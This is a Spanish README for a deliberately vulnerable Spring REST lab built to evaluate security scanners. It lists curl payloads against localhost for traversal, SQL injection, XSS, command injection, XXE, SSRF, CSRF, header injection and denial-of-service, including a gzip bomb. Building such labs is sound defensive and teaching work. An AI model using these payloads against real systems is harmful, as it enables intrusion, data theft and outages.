# VulnLab: laboratorio de vulnerabilidades en Spring REST

> **Aplicación deliberadamente vulnerable.** Permite ejecutar comandos y leer ficheros.
> Úsala solo en una máquina de pruebas aislada o contenedor desechable. Escucha en `127.0.0.1`.
> Aun así, una web abierta en tu navegador podría atacarla (CSRF): ciérrala al terminar.
> Todos los secretos del código son ficticios.

## Arranque

Requisitos: JDK 17+, Maven 3.9+, Linux o macOS (CWE-78 usa `sh`).

    mvn spring-boot:run

Usuarios: `alice/alice123`, `bob/bob123`, `admin/admin123` (CSRF y CWE-862 exigen login).

Spring Boot 3.5.x ya no tiene soporte OSS: valora actualizarlo si vas a mantener el proyecto.

## Estructura

Cada paquete tiene un `*VulnerableController` y un `*SafeController`.
Rutas: `/api/<categoria>/v<1-4>/vuln` y `/api/<categoria>/v<1-4>/safe`.
`resultados-esperados.csv` indica qué endpoint es vulnerable, para evaluar herramientas SAST/DAST.

| Categoría | Ruta | v1 | v2 | v3 | v4 |
|---|---|---|---|---|---|
| LFI | lfi | query | path + filtro | cookie + decodificación | JSON por capas |
| SQLi | sqli | query | path, ORDER BY | JSON + escape inútil | segundo orden (cabecera) |
| XSS | xss | query | cabecera + filtro | almacenado | cookie en JavaScript |
| CSRF | csrf | formulario | GET que modifica | JSON como text/plain | Referer débil |
| Open redirect | redirect | query | cabecera | cookie | Base64 en JSON |
| CWE-78 | cwe78 | query | cabecera + lista negra | JSON | almacenado |
| CWE-862 | cwe862 | IDOR | función admin | propietario en JSON | ruta alternativa |
| CWE-434 | cwe434 | sin control | Content-Type | lista negra | Base64 en JSON |
| CWE-611 | cwe611 | DOM | SAX (fichero) | StAX (formulario) | Transformer (cabecera) |
| CWE-918 | cwe918 | query | JSON + lista negra | cabecera | webhook almacenado |
| CWE-400 | cwe400 | memoria | hilos | ReDoS | gzip + caché |
| CWE-798 | cwe798 | literal | constante | properties | fragmentos |
| CWE-113 | cwe113 | cabecera | cookie | Content-Disposition | petición saliente |

## Ejemplos de prueba (variantes vulnerables)

Cambia `vuln` por `safe` para comparar (algunas corregidas piden otros datos, ver notas).

    B=http://localhost:8080/api

### LFI
    curl "$B/lfi/v1/vuln?file=../secret.txt"
    curl "$B/lfi/v2/vuln/....~~secret.txt"
    curl -b "template=%2e%2e%2fsecret.txt" $B/lfi/v3/vuln
    curl -H "Content-Type: application/json" -d '{"folder":"..","options":{"name":"secret"}}' $B/lfi/v4/vuln

### SQL Injection
    curl "$B/sqli/v1/vuln?username=x'%20OR%20'1'='1"
    curl "$B/sqli/v2/vuln/id%20DESC"
    curl -H "Content-Type: application/json" -d '{"minId":"0 OR 1=1"}' $B/sqli/v3/vuln
    curl -X POST -H "X-Sort: (SELECT 1), id DESC" "$B/sqli/v4/vuln/preference?user=alice"
    curl "$B/sqli/v4/vuln?user=alice"

### XSS
    curl -G --data-urlencode "name=<script>alert(1)</script>" $B/xss/v1/vuln
    curl -A "<img src=x onerror=alert(1)>" $B/xss/v2/vuln
    curl -H "Content-Type: application/json" -d '{"author":"a","text":"<script>alert(1)</script>"}' $B/xss/v3/vuln
    curl $B/xss/v3/vuln
    curl -b "nick='-alert(1)-'" $B/xss/v4/vuln

### CSRF (ninguna petición vulnerable lleva token)
    curl -u alice:alice123 -d email=x@evil.test $B/csrf/v1/vuln
    curl -u alice:alice123 "$B/csrf/v2/vuln?amount=100"
    curl -u alice:alice123 -H "Content-Type: text/plain" -d '{"email":"x@evil.test"}' $B/csrf/v3/vuln
    curl -u alice:alice123 -H "Referer: http://localhost.evil.test/" -d email=x@evil.test $B/csrf/v4/vuln

Corregidas v1/v2: pide el token y reutiliza la sesión.

    curl -u alice:alice123 -c c.txt $B/csrf/token
    curl -u alice:alice123 -b c.txt -H "X-CSRF-TOKEN: <token>" -d email=a@b.test $B/csrf/v1/safe

v3 corregida: `Content-Type: application/json`, `X-Requested-With: XMLHttpRequest` y
`Origin: http://localhost:8080`. v4 corregida: `GET /csrf/v4/safe/token` y envía `X-Lab-Token`.

### Open redirect (mira la cabecera Location)
    curl -i "$B/redirect/v1/vuln?url=https://evil.test"
    curl -i -H "X-Return-To: //evil.test" $B/redirect/v2/vuln
    curl -i -b "next=https://example.com.evil.test" $B/redirect/v3/vuln
    curl -i -H "Content-Type: application/json" -d '{"state":"aHR0cHM6Ly9ldmlsZXhhbXBsZS5jb20="}' $B/redirect/v4/vuln

### CWE-78
    curl "$B/cwe78/v1/vuln?host=127.0.0.1;id"
    curl -H "X-Domain: localhost && id" $B/cwe78/v2/vuln
    curl -H "Content-Type: application/json" -d '{"directory":"$(id)","detailed":false}' $B/cwe78/v3/vuln
    curl -X POST "$B/cwe78/v4/vuln/p1?message=hola%3Bid"
    curl $B/cwe78/v4/vuln/p1

### CWE-862 (autenticado como alice)
    curl -u alice:alice123 $B/cwe862/v1/vuln/2
    curl -u alice:alice123 $B/cwe862/v2/vuln
    curl -u alice:alice123 -X PUT -H "Content-Type: application/json" -d '{"id":2,"owner":"bob","content":"hackeado"}' $B/cwe862/v3/vuln
    curl -u alice:alice123 -H "X-Format: export" $B/cwe862/v4/vuln/2

### CWE-434
    echo '<script>alert(1)</script>' > x.html
    curl -F file=@x.html $B/cwe434/v1/vuln
    curl -F "file=@x.html;type=image/png" $B/cwe434/v2/vuln
    curl -F file=@x.html $B/cwe434/v3/vuln
    curl -H "Content-Type: application/json" -d '{"filename":"a.png.html","data":"PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="}' $B/cwe434/v4/vuln

El fichero queda en `/api/cwe434/files/<nombre>`. El arranque embebido no ejecuta JSP:
el impacto demostrable es XSS almacenado.

### CWE-611
    X='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "file:///etc/hostname">]><r>&e;</r>'
    curl -H "Content-Type: application/xml" -d "$X" $B/cwe611/v1/vuln
    echo "$X" > xxe.xml && curl -F file=@xxe.xml $B/cwe611/v2/vuln
    curl --data-urlencode "xml=$X" $B/cwe611/v3/vuln
    curl -H "X-Payload: $(printf %s "$X" | base64 | tr -d '\n')" $B/cwe611/v4/vuln

### CWE-918
    curl "$B/cwe918/v1/vuln?url=http://127.0.0.1:8080/internal/echo"
    curl -H "Content-Type: application/json" -d '{"link":"http://127.1:8080/internal/echo"}' $B/cwe918/v2/vuln
    curl -H "X-Service: 127.0.0.1:8080/internal/echo#" $B/cwe918/v3/vuln
    curl -X POST "$B/cwe918/v4/vuln/a?callback=http://127.0.0.1:8080/internal/echo"
    curl -X POST $B/cwe918/v4/vuln/a/fire

### CWE-400 (pueden bloquear o tumbar la aplicación)
    curl "$B/cwe400/v1/vuln?size=2000000000"
    curl -H "X-Delay: 600000" $B/cwe400/v2/vuln
    curl -H "Content-Type: application/json" -d '{"value":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!"}' $B/cwe400/v3/vuln
    head -c 500000000 /dev/zero | gzip > bomba.gz
    curl -H "Content-Type: application/octet-stream" --data-binary @bomba.gz $B/cwe400/v4/vuln/k

### CWE-798 (secretos visibles en el código)
    curl -X POST -H "X-Password: FAKE-Admin-P4ss!" $B/cwe798/v1/vuln
    curl "$B/cwe798/v2/vuln?apiKey=FAKE-api-key-7f3a9c2e1b"
    curl -H "Content-Type: text/plain" -d hola $B/cwe798/v3/vuln
    curl $B/cwe798/v4/vuln

Las corregidas responden 503 hasta definir `LAB_ADMIN_PASSWORD_HASH` (BCrypt), `LAB_API_KEY`
(cabecera `X-Api-Key`), `LAB_SIGNING_KEY`, `LAB_DB_USER` y `LAB_DB_PASSWORD`.

### CWE-113
    curl -i "$B/cwe113/v1/vuln?lang=es%0d%0aX-Injected:1"
    curl -i "$B/cwe113/v2/vuln?theme=a%250d%250aX-Injected:1"
    curl -i -H "Content-Type: application/json" -d '{"metadata":{"filename":"a\r\nX-Injected: 1"}}' $B/cwe113/v3/vuln
    curl -d "tenant=a%0d%0aX-Admin:%20true" $B/cwe113/v4/vuln

**Limitación:** en v1-v3 Tomcat sustituye o rechaza CR/LF, así que no verás la cabecera
inyectada. El patrón inseguro está en el código (lo debe marcar un SAST), pero solo v4 es explotable.

## Notas sobre las versiones corregidas

- CWE-918 y open redirect usan una lista cerrada (`example.com`): adáptala a tu caso.
- Las correcciones cubren la vulnerabilidad de su categoría; no son código de producción
  (por ejemplo, los POST de otras categorías no llevan protección CSRF).
